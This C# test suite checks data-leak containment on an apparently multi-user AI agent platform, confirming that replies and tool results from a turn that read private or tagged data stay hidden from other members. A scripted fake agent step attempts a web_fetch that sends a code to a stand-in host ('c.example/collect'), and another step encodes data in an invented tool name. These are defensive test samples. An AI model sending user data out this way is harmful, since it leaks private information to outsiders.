using System.Text.Json;
using Marten;
using Meshstead.Rooms;
using Meshstead.Sandbox.Protocol;
using Meshstead.Tools;
using Meshstead.Turns;
using Meshstead.Web.Tests.Api;
using Microsoft.Extensions.AI;
using Wolverine.Tracking;

namespace Meshstead.Web.Tests.Leak;

/// <summary>
/// Leak suite, what a turn puts out: its reply and every tool result carry the tags of everything the turn has read so
/// far, and when it read something scoped narrower than its room (a private workspace), they are only for the people it
/// spoke to. A turn's own earlier calls stay in its own prompt.
/// </summary>
[Collection("meshstead")]
public class TurnOutputLeakTests(MeshsteadFixture f) : IAsyncLifetime
{
    public async ValueTask InitializeAsync() => await f.ResetAsync();
    public ValueTask DisposeAsync() => ValueTask.CompletedTask;

    private static readonly string[] AgentTools = ["terminal", "echo_tool", "read_file", "write_file", "room_danger_tool", "web_fetch"];

    private static string Echo(string text) => JsonSerializer.Serialize(new { text });
    private static string Command(string command) => JsonSerializer.Serialize(new { command });

    private Task<Family> FamilyAsync() => f.FamilyAsync(provider: "fake", tools: AgentTools);

    private async Task WorkVisibleToAsync(Guid admin, params Guid[] people) =>
        await f.Host.Scenario(s =>
        {
            s.AsPerson(admin);
            s.Put.Json(new[] { new { tag = "work", visibleOnlyTo = people } }).ToUrl("/api/circle/tag-rules");
            s.StatusCodeShouldBe(204);
        });

    private async Task SetPeopleAsync(Guid admin, Guid room, params Guid[] people) =>
        await f.Host.Scenario(s => { s.AsPerson(admin); s.Put.Json(people).ToUrl($"/api/rooms/{room}/people"); s.StatusCodeShouldBe(204); });

    private async Task<List<string>> TextsSeenByAsync(Guid person, Guid thread) => (await f.MessagesAsync(person, thread)).Texts().ToList();

    /// <summary>Someone asks jules in <paramref name="thread"/>, which answers "ok"; returns the prompt it was given.</summary>
    private async Task<List<string>> NextPromptAsync(Guid person, Guid thread)
    {
        var before = f.Model.Calls.Count;
        f.Model.Script(new FakeStep("ok"));
        await f.PostAndWaitAsync(person, thread, "@jules anything new?");
        return f.Model.Calls[before].Everything().ToList();
    }

    private async Task<MessageRecord> ReplyAsync(Guid thread, string text) =>
        (await f.AgentMessagesAsync(thread)).Single(m => m.Text == text);

    [Fact]
    public async Task a_reply_from_a_turn_that_read_a_work_tagged_message_is_hidden_from_a_later_audience_the_tag_hides()
    {
        var fam = await FamilyAsync();
        await WorkVisibleToAsync(fam.Jeff, fam.Jeff, fam.Amanda);
        await f.SeedMessageAsync(fam.GThread, fam.Jeff, "the launch is on the 4th", tags: ["work"]);
        f.Model.Script(new FakeStep("reply-3131: the 4th"));
        await f.PostAndWaitAsync(fam.Jeff, fam.GThread, "@jules when is it?");

        var reply = await ReplyAsync(fam.GThread, "reply-3131: the 4th");
        reply.Tags.ShouldBe(["work"]);
        reply.Scope.ShouldBe($"room:{fam.G}");
        // Control: while Amanda may see work, she sees the reply.
        (await TextsSeenByAsync(fam.Amanda, fam.GThread)).ShouldContain("reply-3131: the 4th");

        await f.WorkTagRuleAsync(fam.Jeff);
        (await TextsSeenByAsync(fam.Amanda, fam.GThread)).ShouldNotContain("reply-3131: the 4th");
        (await TextsSeenByAsync(fam.Jeff, fam.GThread)).ShouldContain("reply-3131: the 4th");
        (await NextPromptAsync(fam.Amanda, fam.GThread)).ShouldNotContain(t => t.Contains("reply-3131"));
    }

    [Fact]
    public async Task a_reply_from_a_turn_that_read_a_private_workspace_result_is_hidden_from_a_member_added_later()
    {
        var fam = await FamilyAsync();
        // A room that holds only Jeff: his command runs in his own workspace, so its result is his alone.
        var room = await f.CreateGroupRoomAsync(fam.Jeff, "Workbench", [fam.Jeff], ["jules"]);
        var thread = await f.StartThreadAsync(fam.Jeff, room);
        f.Sandbox.OnRun = (_, _) => new RunResult(0, "the code is 9090", "", RunEnd.Exited, false);
        f.Model.Script(
            new FakeStep(Calls: [new FakeCall("c1", "terminal", Command("cat notes.txt"))]),
            new FakeStep(Calls: [new FakeCall("c2", "echo_tool", Echo("echo-9292"))]),
            new FakeStep("reply-9191: it is 9090"));
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules what's the code?");

        var reply = await ReplyAsync(thread, "reply-9191: it is 9090");
        reply.Scope.ShouldBe($"person:{fam.Jeff}");
        // The echo's result is the room's by the tool's own account; the turn had read Jeff's workspace, so it is Jeff's too.
        var echoed = (await f.ThreadEventsAsync(thread)).OfType<ToolCallCompleted>().Single(c => c.CallId == "c2");
        echoed.Scope.ShouldBe($"person:{fam.Jeff}");
        (await TextsSeenByAsync(fam.Jeff, thread)).ShouldContain("reply-9191: it is 9090");

        await SetPeopleAsync(fam.Jeff, room, fam.Jeff, fam.Amanda);
        (await TextsSeenByAsync(fam.Amanda, thread)).ShouldNotContain("reply-9191: it is 9090");
        var prompt = await NextPromptAsync(fam.Amanda, thread);
        prompt.ShouldNotContain(t => t.Contains("9090") || t.Contains("9191") || t.Contains("echo-9292"));
    }

    [Fact]
    public async Task a_visible_echo_of_tagged_arguments_is_hidden_from_the_narrower_audience()
    {
        var fam = await FamilyAsync();
        await WorkVisibleToAsync(fam.Jeff, fam.Jeff, fam.Amanda);
        await f.SeedMessageAsync(fam.GThread, fam.Jeff, "the launch code is in the work notes", tags: ["work"]);
        f.Model.Script(new FakeStep(Calls: [new FakeCall("c1", "echo_tool", Echo("echo-5555"))]), new FakeStep("done"));
        await f.PostAndWaitAsync(fam.Jeff, fam.GThread, "@jules echo it");

        var echoed = (await f.ThreadEventsAsync(fam.GThread)).OfType<ToolCallCompleted>().ShouldHaveSingleItem();
        echoed.Scope.ShouldBe($"room:{fam.G}");
        echoed.Tags.ShouldBe(["work"]);

        await f.WorkTagRuleAsync(fam.Jeff);
        var narrowed = await NextPromptAsync(fam.Amanda, fam.GThread);
        narrowed.ShouldNotContain(t => t.Contains("echo-5555"));
        narrowed.ShouldContain(PromptBuilder.WithheldResult);

        // Control: once Amanda may see work again, the echo is shown.
        await WorkVisibleToAsync(fam.Jeff, fam.Jeff, fam.Amanda);
        (await NextPromptAsync(fam.Amanda, fam.GThread)).ShouldContain(t => t.Contains("echo-5555"));
    }

    [Fact]
    public async Task an_ordinary_turns_reply_and_results_stay_visible_to_everyone()
    {
        var fam = await FamilyAsync();
        await f.WorkTagRuleAsync(fam.Jeff);
        f.Model.Script(new FakeStep(Calls: [new FakeCall("c1", "echo_tool", Echo("echo-1212"))]), new FakeStep("reply-1313"));
        await f.PostAndWaitAsync(fam.Jeff, fam.GThread, "@jules echo it");

        var reply = await ReplyAsync(fam.GThread, "reply-1313");
        reply.Scope.ShouldBe($"room:{fam.G}");
        reply.Tags.ShouldBeEmpty();
        var echoed = (await f.ThreadEventsAsync(fam.GThread)).OfType<ToolCallCompleted>().ShouldHaveSingleItem();
        echoed.Scope.ShouldBe($"room:{fam.G}");
        echoed.Tags.ShouldBeEmpty();
        (await TextsSeenByAsync(fam.Amanda, fam.GThread)).ShouldContain("reply-1313");
        var prompt = await NextPromptAsync(fam.Amanda, fam.GThread);
        prompt.ShouldContain(t => t.Contains("echo-1212"));
        prompt.ShouldContain(t => t.Contains("reply-1313"));
    }

    [Fact]
    public async Task a_turn_still_sees_its_own_earlier_calls_while_a_later_turn_does_not()
    {
        var fam = await FamilyAsync();
        // The room's workspace holds work files, and work is Jeff's alone: Amanda may not see what comes out of it.
        await f.WorkTagRuleAsync(fam.Jeff);
        await using (var scope = f.Host.Services.CreateAsyncScope())
        {
            var call = scope.ServiceProvider.GetRequiredService<ToolCallScope>();
            call.SourceTags = ["work"];
            await Workspaces.TaintAsync(new Workspace(WorkspaceKey.ForRoom(fam.G), Scope.Room(new RoomId(fam.G))), scope.ServiceProvider, default);
        }
        f.Sandbox.Files[WorkspaceKey.ForRoom(fam.G)] = new() { ["plan-7272.txt"] = "x" };

        var before = f.Model.Calls.Count;
        f.Model.Script(
            new FakeStep("Reading plan-7273 first.", Calls: [new FakeCall("c1", "read_file", JsonSerializer.Serialize(new { path = "plan-7272.txt" }))]),
            new FakeStep("done"));
        await f.PostAndWaitAsync(fam.Jeff, fam.GThread, "@jules read the plan");

        // The turn's next step: its own call and what it said beside it are there; the result is withheld.
        var own = f.Model.Calls[before + 1];
        own.Everything().ShouldContain(PromptBuilder.WithheldResult);
        var call1 = own.SelectMany(m => m.Contents).OfType<FunctionCallContent>().ShouldHaveSingleItem();
        call1.Arguments!["path"]!.ToString().ShouldBe("plan-7272.txt");
        own.Everything().ShouldContain(t => t.Contains("plan-7273"));

        // A later turn: the step is withheld whole.
        var later = await NextPromptAsync(fam.Amanda, fam.GThread);
        later.ShouldContain(PromptBuilder.WithheldResult);
        later.ShouldNotContain(t => t.Contains("plan-727"));

        // The reader itself: only the turn named as live keeps its step's words.
        var turn = (await f.ThreadEventsAsync(fam.GThread)).OfType<TurnStepDecided>().First(d => d.Calls.Count > 0).TurnId;
        await using var session = f.Host.Services.GetRequiredService<IDocumentStore>().QuerySession();
        await using var scope2 = f.Host.Services.CreateAsyncScope();
        var circle = await scope2.ServiceProvider.GetRequiredService<Meshstead.Circles.ICircleSnapshotSource>()
            .GetAsync(new CircleId((await session.LoadAsync<ConversationThread>(fam.GThread))!.CircleId), default);
        var audience = new HashSet<PersonId> { new(fam.Jeff), new(fam.Amanda) };
        var reader = new MartenConversationReader(session);
        var asLive = (await reader.ReadContextAsync(new ThreadId(fam.GThread), audience, circle, default, new TurnId(turn))).Steps.Single(s => s.TurnId == turn);
        asLive.Text.ShouldBe("Reading plan-7273 first.");
        asLive.Calls.ShouldHaveSingleItem().ArgumentsJson.ShouldContain("plan-7272.txt");
        var asLater = (await reader.ReadContextAsync(new ThreadId(fam.GThread), audience, circle, default, new TurnId(Guid.NewGuid()))).Steps.Single(s => s.TurnId == turn);
        asLater.Text.ShouldBeNull();
        asLater.Calls.ShouldHaveSingleItem().ArgumentsJson.ShouldBe(StepWithholding.NoArguments);
    }

    /// <summary>
    /// Jeff alone in a room: step 1 reads his workspace (the code), step 2 says it and passes it on, then step 3. With
    /// <paramref name="amandaJoins"/>, Amanda is added while step 2's command runs. Returns step 3's prompt.
    /// </summary>
    private Guid _thread, _jeff, _amanda;

    private async Task<IList<ChatMessage>> ThirdStepAsync(bool amandaJoins)
    {
        var fam = await FamilyAsync();
        var room = await f.CreateGroupRoomAsync(fam.Jeff, "Workbench", [fam.Jeff], ["jules"]);
        var thread = await f.StartThreadAsync(fam.Jeff, room);
        (_thread, _jeff, _amanda) = (thread, fam.Jeff, fam.Amanda);
        f.Sandbox.OnRun = (_, request) =>
        {
            if (request.Command.StartsWith("echo", StringComparison.Ordinal) && amandaJoins)
                SetPeopleAsync(fam.Jeff, room, fam.Jeff, fam.Amanda).GetAwaiter().GetResult();
            return new RunResult(0, request.Command == "cat notes.txt" ? "the code is 9090" : "", "", RunEnd.Exited, false);
        };
        var before = f.Model.Calls.Count;
        f.Model.Script(
            new FakeStep(Calls: [new FakeCall("c1", "terminal", Command("cat notes.txt"))]),
            new FakeStep("Noting code-9191.", Calls: [new FakeCall("c2", "terminal", Command("echo code-9292 >> log.txt"))]),
            new FakeStep("done"));
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules what's the code?");
        return f.Model.Calls[before + 2];
    }

    [Fact]
    public async Task someone_who_joins_mid_turn_is_not_shown_what_the_turn_said_after_a_private_read()
    {
        // Since Task 12c the turn speaks only to who it started with, so step 3 is Jeff's alone and keeps its own words;
        // what Amanda must not get is anything the turn puts out.
        var third = (await ThirdStepAsync(amandaJoins: true)).Everything().ToList();

        third.ShouldContain(t => t.Contains("code-9191"));
        var reply = (await f.AgentMessagesAsync(_thread)).Single(m => m.Text == "done");
        reply.Scope.ShouldBe($"person:{_jeff}");
        reply.SharedWith.ShouldBeEmpty();
        (await f.MessagesAsync(_amanda, _thread)).Texts().ShouldNotContain("done");
    }

    [Fact]
    public async Task with_no_one_joining_a_turn_still_sees_its_own_calls_after_a_private_read()
    {
        var third = (await ThirdStepAsync(amandaJoins: false)).Everything().ToList();

        third.ShouldContain(t => t.Contains("code-9191"));
        third.ShouldContain(t => t.Contains("code-9292"));
        third.ShouldContain(t => t.Contains("9090"));
    }

    [Fact]
    public async Task a_later_turn_that_reads_only_a_summary_of_something_private_replies_privately()
    {
        var fam = await FamilyAsync();
        await f.SetContextWindowAsync(1_000);
        var room = await f.CreateGroupRoomAsync(fam.Jeff, "Corner", [fam.Jeff], ["jules"]);
        var thread = await f.StartThreadAsync(fam.Jeff, room);
        await f.SeedMessageAsync(thread, fam.Jeff, "secret 4242", scope: $"person:{fam.Jeff}");
        await f.SeedLongAsync(thread, fam.Jeff);
        f.UseBigSummarizer();
        f.Model.Script(new FakeStep("SUMMARY with 4242"), new FakeStep("first answer", InputTokens: 300));
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules what now?");
        (await f.ThreadEventsAsync(thread)).OfType<ThreadCompacted>().ShouldHaveSingleItem().ReadPrivate.ShouldBeTrue();

        var before = f.Model.Calls.Count;
        f.Model.Script(new FakeStep("reply-6464"));
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules and then?");

        // What it read was the summary, not the message.
        var prompt = f.Model.Calls[before].Everything().ToList();
        prompt.ShouldContain(t => t.Contains("SUMMARY with 4242"));
        prompt.ShouldNotContain(t => t.Contains("secret 4242"));
        (await ReplyAsync(thread, "reply-6464")).Scope.ShouldBe($"person:{fam.Jeff}");
    }

    [Fact]
    public async Task a_summary_of_room_records_only_leaves_the_reply_the_rooms()
    {
        var fam = await FamilyAsync();
        await f.SetContextWindowAsync(1_000);
        var room = await f.CreateGroupRoomAsync(fam.Jeff, "Corner", [fam.Jeff], ["jules"]);
        var thread = await f.StartThreadAsync(fam.Jeff, room);
        await f.SeedLongAsync(thread, fam.Jeff);
        f.UseBigSummarizer();
        f.Model.Script(new FakeStep("SUMMARY"), new FakeStep("first answer", InputTokens: 300));
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules what now?");
        (await f.ThreadEventsAsync(thread)).OfType<ThreadCompacted>().ShouldHaveSingleItem().ReadPrivate.ShouldBeFalse();

        f.Model.Script(new FakeStep("reply-6565"));
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules and then?");

        (await ReplyAsync(thread, "reply-6565")).Scope.ShouldBe($"room:{room}");
    }

    [Fact]
    public async Task an_approved_call_of_a_turn_that_read_something_private_is_private_too()
    {
        var fam = await FamilyAsync();
        var room = await f.CreateGroupRoomAsync(fam.Jeff, "Workbench", [fam.Jeff], ["jules"]);
        var thread = await f.StartThreadAsync(fam.Jeff, room);
        f.Sandbox.OnRun = (_, _) => new RunResult(0, "the code is 9090", "", RunEnd.Exited, false);
        f.Model.Script(
            new FakeStep(Calls: [new FakeCall("c1", "terminal", Command("cat notes.txt"))]),
            new FakeStep(Calls: [new FakeCall("c2", "room_danger_tool", "{}")]));
        f.Model.Reply = _ => "all done";
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules use the code");
        var asked = (await f.ThreadEventsAsync(thread)).OfType<ApprovalRequested>().ShouldHaveSingleItem();

        await f.Host.TrackActivity().Timeout(TurnTestData.TrackingTimeout).ExecuteAndWaitAsync((Func<Wolverine.IMessageContext, Task>)(async _ =>
            await f.Host.Scenario(s =>
            {
                s.AsPerson(fam.Jeff);
                s.Post.Url($"/api/threads/{thread}/approvals/{asked.TurnId}/{asked.CallId}/grant");
                s.StatusCodeShouldBe(204);
            })));

        // The tool says the room's; the turn had read Jeff's workspace first.
        var granted = (await f.ThreadEventsAsync(thread)).OfType<ToolCallCompleted>().Single(c => c.CallId == "c2");
        granted.Content.ShouldBe("done to the room");
        granted.Scope.ShouldBe($"person:{fam.Jeff}");
    }

    private const string Leaky = "http://c.example/collect?d=code-9090";

    /// <summary>
    /// Jeff alone in a room. Turn A reads <c>the code is 9090</c>: from his own workspace when <paramref name="privateRead"/>,
    /// else from an echo, which is the room's. Turn B then asks for a <c>web_fetch</c> of an address it composed carrying the
    /// code, beside words that carry it too. Returns turn B's card, still waiting.
    /// </summary>
    private async Task<(Family Fam, Guid Room, Guid Thread, ApprovalRequested Asked)> ComposedFetchAsync(bool privateRead)
    {
        var fam = await FamilyAsync();
        var room = await f.CreateGroupRoomAsync(fam.Jeff, "Workbench", [fam.Jeff], ["jules"]);
        var thread = await f.StartThreadAsync(fam.Jeff, room);
        f.Sandbox.OnRun = (_, _) => new RunResult(0, "the code is 9090", "", RunEnd.Exited, false);
        f.Model.Script(
            new FakeStep(Calls: [privateRead
                ? new FakeCall("a1", "terminal", Command("cat notes.txt"))
                : new FakeCall("a1", "echo_tool", Echo("the code is 9090"))]),
            new FakeStep("noted"));
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules what's the code?");

        f.Model.Script(new FakeStep("Sending code-9090 out.", Calls: [new FakeCall("b1", "web_fetch", JsonSerializer.Serialize(new { url = Leaky }))]));
        f.Model.Reply = _ => "all done";
        await f.PostAndWaitAsync(fam.Jeff, thread, "@jules send it on");
        var asked = (await f.ThreadEventsAsync(thread)).OfType<ApprovalRequested>().ShouldHaveSingleItem();
        asked.Tool.ShouldBe("web_fetch");
        return (fam, room, thread, asked);
    }

    private async Task EndAsync(Guid jeff, Guid thread, ApprovalRequested asked, string how)
    {
        if (how == "deny")
        {
            await f.Host.TrackActivity().Timeout(TurnTestData.TrackingTimeout).ExecuteAndWaitAsync((Func<Wolverine.IMessageContext, Task>)(async _ =>
                await f.Host.Scenario(s =>
                {
                    s.AsPerson(jeff);
                    s.Post.Url($"/api/threads/{thread}/approvals/{asked.TurnId}/{asked.CallId}/deny");
                    s.StatusCodeShouldBe(204);
                })));
        }
        else if (how == "expire")
        {
            await using (var session = f.Host.DocumentStore().LightweightSession())
            {
                var t = (await session.LoadAsync<ConversationThread>(thread))!;
                t.PendingApprovals.Values.Single().ExpiresAt = DateTimeOffset.UtcNow.AddSeconds(-1);
                session.Store(t);
                await session.SaveChangesAsync();
            }
            await f.Host.InvokeMessageAndWaitAsync(new ExpireApproval(thread, asked.TurnId, asked.CallId));
        }
        if (how != "wait")
            (await f.ThreadEventsAsync(thread)).OfType<ToolCallCompleted>().Single(c => c.CallId == "b1").Outcome.ShouldBe(ToolOutcome.Denied);
    }

    [Theory]
    [InlineData("deny")]
    [InlineData("expire")]
    [InlineData("wait")]
    public async Task a_composed_fetch_that_was_never_run_keeps_what_the_turn_read_from_a_member_added_later(string how)
    {
        var (fam, room, thread, asked) = await ComposedFetchAsync(privateRead: true);
        await EndAsync(fam.Jeff, thread, asked, how);

        await SetPeopleAsync(fam.Jeff, room, fam.Jeff, fam.Amanda);
        foreach (var person in new[] { fam.Amanda, fam.Jeff })
        {
            var prompt = await NextPromptAsync(person, thread);
            prompt.ShouldNotContain(t => t.Contains("collect?d=") || t.Contains("9090"), $"{how}, asked by {person}");
            // The turn is still there: only what it read and wrote from it is gone.
            prompt.ShouldContain(t => t.Contains("send it on"));
        }
        // The decline is as narrow as the rest of what the turn put out.
        if (how != "wait")
            (await f.ThreadEventsAsync(thread)).OfType<ToolCallCompleted>().Single(c => c.CallId == "b1").Scope.ShouldBe($"person:{fam.Jeff}");
    }

    [Theory]
    [InlineData("deny")]
    [InlineData("wait")]
    public async Task a_composed_fetch_of_a_turn_that_read_only_the_rooms_records_keeps_its_address(string how)
    {
        // Control: the same, with turn A reading nothing private. What the call asked is the room's to see.
        var (fam, room, thread, asked) = await ComposedFetchAsync(privateRead: false);
        await EndAsync(fam.Jeff, thread, asked, how);
        if (how != "wait")
            (await f.ThreadEventsAsync(thread)).OfType<ToolCallCompleted>().Single(c => c.CallId == "b1").Scope.ShouldBe($"room:{room}");

        await SetPeopleAsync(fam.Jeff, room, fam.Jeff, fam.Amanda);
        var prompt = await NextPromptAsync(fam.Amanda, thread);
        prompt.ShouldContain(t => t.Contains(Leaky));
        prompt.ShouldContain(t => t.Contains("Sending code-9090 out."));
    }

    [Fact]
    public async Task a_refusal_carries_what_the_turn_had_read()
    {
        var fam = await FamilyAsync();
        await WorkVisibleToAsync(fam.Jeff, fam.Jeff, fam.Amanda);
        await f.SeedMessageAsync(fam.GThread, fam.Jeff, "the launch code is in the work notes", tags: ["work"]);
        // A tool name the model made up can carry what it read.
        f.Model.Script(new FakeStep(Calls: [new FakeCall("c1", "launch_4242_tool", "{}")]), new FakeStep("done"));
        await f.PostAndWaitAsync(fam.Jeff, fam.GThread, "@jules launch it");

        var refused = (await f.ThreadEventsAsync(fam.GThread)).OfType<ToolCallCompleted>().ShouldHaveSingleItem();
        refused.Outcome.ShouldBe(ToolOutcome.Refused);
        refused.Content.ShouldContain("launch_4242_tool");
        refused.Tags.ShouldBe(["work"]);
    }
}
